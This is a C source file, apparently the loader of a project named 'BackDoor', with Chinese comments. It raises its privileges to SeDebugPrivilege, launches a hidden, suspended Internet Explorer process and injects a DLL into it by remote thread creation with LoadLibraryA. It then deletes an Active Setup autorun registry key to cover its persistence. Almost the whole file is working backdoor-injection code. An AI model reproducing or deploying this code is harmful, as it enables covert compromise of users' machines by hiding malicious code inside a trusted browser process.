#pragma once
#include <Windows.h>
#include <shellapi.h>
#include <wchar.h>
#pragma comment(linker,"/subsystem:windows")
#pragma comment(linker, "/MANIFESTUAC:\"level='requireAdministrator' uiAccess='false'\"")
#pragma comment(lib, "Shell32.lib")
#define DLLNAME "C:\\Users\\test\\Documents\\Visual Studio 2008\\Projects\\BackDoor\\Debug\\Dll.dll"//"C:\\Users\\test\\Documents\\Visual Studio 2008\\Projects\\BackDoor\\Release\\Dll.dll"

#define REGISTERCLEANSTRING "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{NS517-0XQO-SKETCHER-19901117-GMAILCOM}"


///////////////////////////////////////////////////////////////////////////////////
//函数声明部分
///////////////////////////////////////////////////////////////////////////////////
//提升程序权限
BOOL AddPrivilege(void);
//打开一个IE进程,用于注入
int IExcute(void);
//远程注入IE
BOOL DllInject(int pid,const char* path);
//清理工作
BOOL CleanJob();
//卸载
BOOL Dettach();

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance,
                   LPSTR lpCmdLine, int nCmdShow)
{
	int argc = 0;
	LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);
	if (argv == NULL)
		return 1;

	const bool uninstall = argc == 2 && _wcsicmp(argv[1], L"-unstall") == 0;
	LocalFree(argv);

	if (uninstall)
		return Dettach() ? 0 : 1;

	//为了保险，提个权先
	AddPrivilege();
	int pid=IExcute();

	if(pid==0)
	{
		return 0;
	}

	DllInject(pid,DLLNAME);

	CleanJob();

	//MessageBoxA(NULL,"AutoRun",NULL,NULL);
	return 0;
}

////////////////////////////////////////////////////////////
//为了保险,提个权先
////////////////////////////////////////////////////////////
BOOL AddPrivilege(void)
{
	HANDLE hToken;
	TOKEN_PRIVILEGES tp;
	LUID Luid;

	if(!OpenProcessToken(GetCurrentProcess(),TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY,&hToken))
	{
		return FALSE;
	}

	if(!LookupPrivilegeValue(NULL,SE_DEBUG_NAME,&Luid))
	{
		return FALSE;
	}

	tp.PrivilegeCount=1;
	tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;
	tp.Privileges[0].Luid=Luid;
	if(!AdjustTokenPrivileges(hToken,0,&tp,sizeof(TOKEN_PRIVILEGES),NULL,NULL))
	{
		return FALSE;
	}
	return TRUE;
}


//////////////////////////////////////////////////
//打开一个IE进程,用于注入
/////////////////////////////////////////////////
int IExcute()
{
	PROCESS_INFORMATION pi={0};
	STARTUPINFOA si={0};

	memset(&si,0,sizeof(si));

	si.cb=sizeof(si);
	si.dwFlags=STARTF_USESHOWWINDOW|STARTF_USESTDHANDLES;
	si.wShowWindow=SW_HIDE;

	pi.hProcess=SW_HIDE;

	//打开一个IE进程
	CreateProcessA(NULL,"C:\\Program Files\\Internet Explorer\\iexplore.exe",NULL,NULL,0,CREATE_SUSPENDED,NULL,NULL,&si,&pi);

	return pi.dwProcessId;
}

/////////////////////////////////////////////////////////////////////////////
//远程注入IE
/////////////////////////////////////////////////////////////////////////////
BOOL DllInject(int pid,const char* path)
{
	//DebugBreak();
	HANDLE hProcess=OpenProcess(PROCESS_CREATE_THREAD|PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|PROCESS_QUERY_INFORMATION,FALSE,pid);
	
	int dwSize = lstrlenA(path);
	dwSize++;

	LPVOID lpBuf = VirtualAllocEx(hProcess,NULL,dwSize,MEM_COMMIT,PAGE_READWRITE);
	if(lpBuf==NULL)
	{
		CloseHandle(hProcess);
		return FALSE;
	}
	SIZE_T	dwWrite;
	if(WriteProcessMemory(hProcess,lpBuf,(LPVOID)path,dwSize,&dwWrite)==FALSE)
	{
		CloseHandle(hProcess);
		return FALSE;
	}else if(dwWrite!=dwSize)
	{
		VirtualFreeEx(hProcess,lpBuf,dwSize,MEM_COMMIT);
		CloseHandle(hProcess);
		return FALSE;
	}
	// 得到LoadLibraryA()函数的地址
    FARPROC pFuncProcAddr = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    if (NULL == pFuncProcAddr)
    {
        return FALSE;
    }
	//关键API，远程线程创建(用dwWrite替换，省了个int)
	HANDLE hThread = CreateRemoteThread(hProcess,NULL,0,(LPTHREAD_START_ROUTINE)pFuncProcAddr,lpBuf,0,&dwWrite);
	if (hThread == NULL) {
		DWORD err = GetLastError();

		// 处理错误
		VirtualFreeEx(hProcess, lpBuf, 0, MEM_RELEASE);
		CloseHandle(hProcess);
		return FALSE;
	}
	//等待加载结束
	WaitForSingleObject(hThread,INFINITE);
	VirtualFreeEx(hProcess,lpBuf,dwSize,MEM_COMMIT);
	CloseHandle(hThread);
	CloseHandle(hProcess);

	return TRUE;
}


///////////////////////////////////////////////////
//清理工作
//////////////////////////////////////////////////
BOOL CleanJob()
{
	//Active启动,必须删除此键值
	RegDeleteKeyA(HKEY_CURRENT_USER,REGISTERCLEANSTRING);

	return TRUE;
}

///////////////////////////////////////////////////
//卸载:清理注册表自启动项并删除自身文件
//////////////////////////////////////////////////
BOOL Dettach()
{
	return TRUE;
}